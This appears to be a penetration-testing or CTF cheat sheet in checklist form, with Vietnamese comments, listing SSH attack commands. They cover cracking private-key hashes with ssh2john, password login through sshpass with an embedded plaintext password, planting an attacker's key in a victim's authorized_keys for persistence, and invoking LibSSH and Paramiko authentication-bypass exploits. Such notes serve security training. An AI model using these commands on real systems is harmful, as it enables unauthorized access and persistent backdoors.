- [ ] `ssh2john id_rsa > ssh.hash`
- [ ] `ssh2john id_ecdsa > id_ecdsa.hash`
- [ ] `ssh -i id_ecdsa username@x.x.x.x`
- [ ] `sshpass -p 'Rb9kNokjDsjYyH' ssh andrew@172.16.139.20`
- [ ] `ssh-keygen -R 192.168.217.141`  
    xóa bỏ key cũ lưu trên máy
- ssh remote
    - [ ] `ssh-keygen -t ed25519 -f id_ed25519 -N ""`
    - [ ] `cat id_ed25519.pub > authorized_keys ` 
        sau đó tải authorized_keys vào `/home/<user>/.ssh/` của máy nạn nhân
    - [ ] `ssh <user>@<TARGET-IP> -i id_ed25519`

- LibSSH 0.7.6 / 0.8.4 - Unauthorized Access
	- [ ] https://www.exploit-db.com/exploits/46307
	- [ ] `python3 exploit.py <hostname_hoac_ip> <port> "<command>"`
- Paramiko 2.4.1 - Authentication Bypass
	- [ ] `nano /etc/proxychains.conf`
	```
	[ProxyList] 
	# add proxy here ... 
	# meanwile # defaults set to "tor" 
	#socks4 127.0.0.1 9050
	http <Target-IP> <Port>
	```
	- [ ] `http <Target-IP> <Port>`
	- [ ] `proxychains curl http://127.0.0.1:2222`